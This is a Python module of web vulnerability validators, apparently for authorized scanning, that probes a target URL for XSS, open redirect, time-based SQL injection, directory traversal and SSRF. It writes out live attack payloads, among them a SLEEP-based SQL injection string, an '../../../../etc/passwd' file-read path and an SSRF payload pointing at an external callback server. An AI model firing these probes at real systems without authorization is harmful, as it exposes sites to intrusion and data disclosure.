import requests
import time
from uuid import uuid4
from bs4 import BeautifulSoup

# A placeholder for a callback server to test SSRF
# In a real scenario, use a service like webhook.site or a custom VPS.
CALLBACK_SERVER_URL = "https://webhook.site/your_unique_id" # <--- IMPORTANT: Create your own at webhook.site

def validate_xss(url: str, parameter: str) -> dict:
    """
    Validates a potential XSS vulnerability by injecting a unique, benign payload
    and checking if it's reflected in the response.
    """
    unique_marker = f"LgV-{uuid4().hex[:8]}"
    payload = f"<p data-testid='{unique_marker}'>GeminiValidator</p>"
    
    try:
        params = {parameter: payload}
        response = requests.get(url, params=params, timeout=10, verify=False)
        response.raise_for_status()
        soup = BeautifulSoup(response.text, 'html.parser')
        found_element = soup.find('p', attrs={'data-testid': unique_marker})

        if found_element:
            return {
                "is_vulnerable": True,
                "reasoning": f"A unique payload '{payload}' injected into the '{parameter}' parameter was successfully reflected in the HTML response.",
                "evidence": f"Found tag: {str(found_element)}"
            }
        else:
            return {
                "is_vulnerable": False,
                "reasoning": f"The unique payload injected into '{parameter}' was not found in the HTML response body.",
                "evidence": "Payload not reflected."
            }
    except requests.RequestException as e:
        return {"is_vulnerable": False, "reasoning": f"An error occurred during the request: {str(e)}", "evidence": "Request failed."}

def validate_open_redirect(url: str, parameter: str) -> dict:
    """
    Validates for an Open Redirect vulnerability by checking if the server
    redirects to an external, attacker-controlled domain.
    """
    payload = "https://www.google.com"
    params = {parameter: payload}
    
    try:
        response = requests.get(url, params=params, allow_redirects=False, timeout=10, verify=False)
        
        if response.status_code in [301, 302, 303, 307, 308] and 'Location' in response.headers:
            if "google.com" in response.headers['Location']:
                return {
                    "is_vulnerable": True,
                    "reasoning": f"The application redirected to an external URL ('{response.headers['Location']}') controlled by the payload in the '{parameter}' parameter.",
                    "evidence": f"HTTP Status: {response.status_code}, Location Header: {response.headers['Location']}"
                }

        return {
            "is_vulnerable": False,
            "reasoning": f"The application did not redirect to the specified external URL. Status code: {response.status_code}.",
            "evidence": f"Headers: {response.headers}"
        }
    except requests.RequestException as e:
        return {"is_vulnerable": False, "reasoning": f"An error occurred during the request: {str(e)}", "evidence": "Request failed."}

def validate_sqli(url: str, parameter: str) -> dict:
    """
    Validates for Time-Based Blind SQL Injection by measuring response time.
    """
    payload = "' OR SLEEP(5)-- "
    params = {parameter: payload}
    
    try:
        start_time_normal = time.time()
        requests.get(url, timeout=10, verify=False)
        end_time_normal = time.time()
        baseline_duration = end_time_normal - start_time_normal

        start_time_payload = time.time()
        requests.get(url, params=params, timeout=10, verify=False)
        end_time_payload = time.time()
        payload_duration = end_time_payload - start_time_payload

        if payload_duration > baseline_duration + 4.5:
             return {
                "is_vulnerable": True,
                "reasoning": f"The application's response time was significantly delayed ({payload_duration:.2f}s) when a time-based SQL injection payload was injected, indicating the database processed the SLEEP command.",
                "evidence": f"Baseline response: {baseline_duration:.2f}s, Payload response: {payload_duration:.2f}s."
            }
        else:
            return {
                "is_vulnerable": False,
                "reasoning": "The application's response time did not show a significant delay, suggesting the time-based SQLi payload was not executed.",
                "evidence": f"Baseline response: {baseline_duration:.2f}s, Payload response: {payload_duration:.2f}s."
            }
    except requests.RequestException as e:
        return {"is_vulnerable": False, "reasoning": f"An error occurred during the request: {str(e)}", "evidence": "Request failed."}

def validate_rce_file_read(url: str, parameter: str) -> dict:
    """
    Validates for Local File Inclusion (LFI) by attempting to read a common,
    non-sensitive system file.
    """
    payload = "../../../../etc/passwd"
    params = {parameter: payload}
    
    try:
        response = requests.get(url, params=params, timeout=10, verify=False)
        response.raise_for_status()

        if "root:x:0:0" in response.text:
            return {
                "is_vulnerable": True,
                "reasoning": f"The application response contained content from '/etc/passwd' when a directory traversal payload was injected into the '{parameter}' parameter.",
                "evidence": "Response body contains 'root:x:0:0'."
            }
        else:
            return {
                "is_vulnerable": False,
                "reasoning": "The payload did not result in the inclusion of the target file's content in the response.",
                "evidence": "Content of /etc/passwd not found."
            }
    except requests.RequestException as e:
        return {"is_vulnerable": False, "reasoning": f"An error occurred during the request: {str(e)}", "evidence": "Request failed."}

def validate_ssrf(url: str, parameter: str) -> dict:
    """
    Validates for Server-Side Request Forgery (SSRF) by making the server
    send a request to an external, controlled callback server.
    """
    payload = f"{CALLBACK_SERVER_URL}/{uuid4().hex[:10]}"
    params = {parameter: payload}
    
    try:
        requests.get(url, params=params, timeout=5, verify=False)
        return {
            "is_vulnerable": "pending_manual_check",
            "reasoning": f"An SSRF payload targeting '{payload}' was sent. Please check your callback server at {CALLBACK_SERVER_URL} to confirm if a request was received from the target application's server.",
            "evidence": f"Payload sent. Manual verification required at the callback URL."
        }
    except requests.RequestException as e:
         return {"is_vulnerable": False, "reasoning": f"The request to the application failed: {str(e)}", "evidence": "Could not trigger the SSRF payload."}